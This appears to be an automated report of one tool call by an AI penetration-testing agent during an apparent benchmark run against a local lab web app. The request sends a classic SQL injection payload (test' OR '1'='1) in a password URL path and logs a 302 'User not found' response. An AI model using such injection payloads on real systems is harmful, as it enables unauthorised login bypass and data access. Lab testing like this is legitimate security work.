# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: tool-call-4bf08d3ac614c0a8ebe1599a
- **Identifier**: sqli_or

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form: {}
fuzztag: false
https: auto
max-body-size: 4096
max-requests: 100
method: GET
query: {}
redirect-times: 0
runtime_id: 74bed762-64a1-43a1-98d6-3d8e63272fa3
timeout: 10
url: http://127.0.0.1:32936/password/test%27%20OR%20%271%27%3D%271
variables: {}
``````````

## Execution Result Preview

``````````
RESULT:
{
  "artifact_error": null,
  "body_size": 231,
  "duration_ms": 6,
  "filter_reason": "",
  "filtered": false,
  "keyword": "",
  "keyword_match_count": 0,
  "redirect_count": 0,
  "regexp": "",
  "regexp_match_count": 0,
  "regexp_valid": true,
  "request_built": true,
  "request_completed": true,
  "request_sent": true,
  "response_received": true,
  "status_code": 302,
  "transport_error": null
}

OBSERVATIONS:
[info] request: GET http://127.0.0.1:32936/password/test%27%20OR%20%271%27%3D%271
[info] request packet (208 bytes):
GET /password/test%27%20OR%20%271%27%3D%271 HTTP/1.1
Host: 127.0.0.1:32936
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] response: HTTP/1.1 302 FOUND (body size: 231)
[info] response packet (481 bytes):
HTTP/1.1 302 FOUND
Date: Tue, 01 Dec 2026 03:41:14 GMT
Server: Apache/2.4.67 (Debian)
Location: /?error=User+not+found
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-Type: text/html; charset=utf-8
Content-Length: 231

<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="/?error=User+not+found">/?error=User+not+found</a>. If not, click the link.



ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-105757_pid508295/aispace/7_session_20261201_74bed/task_react-http12700132936every_time_you_-3Mr6DhyC/tool_calls/25_do_http_request_sqli_or/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-105757_pid508295/aispace/7_session_20261201_74bed/task_react-http12700132936every_time_you_-3Mr6DhyC/tool_calls/25_do_http_request_sqli_or/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-105757_pid508295/aispace/7_session_20261201_74bed/task_react-http12700132936every_time_you_-3Mr6DhyC/tool_calls/25_do_http_request_sqli_or/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-105757_pid508295/aispace/7_session_20261201_74bed/task_react-http12700132936every_time_you_-3Mr6DhyC/tool_calls/25_do_http_request_sqli_or/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-105757_pid508295/aispace/7_session_20261201_74bed/task_react-http12700132936every_time_you_-3Mr6DhyC/tool_calls/25_do_http_request_sqli_or/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-105757_pid508295/aispace/7_session_20261201_74bed/task_react-http12700132936every_time_you_-3Mr6DhyC/tool_calls/25_do_http_request_sqli_or/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-105757_pid508295/aispace/7_session_20261201_74bed/task_react-http12700132936every_time_you_-3Mr6DhyC/tool_calls/25_do_http_request_sqli_or/manifest.json)
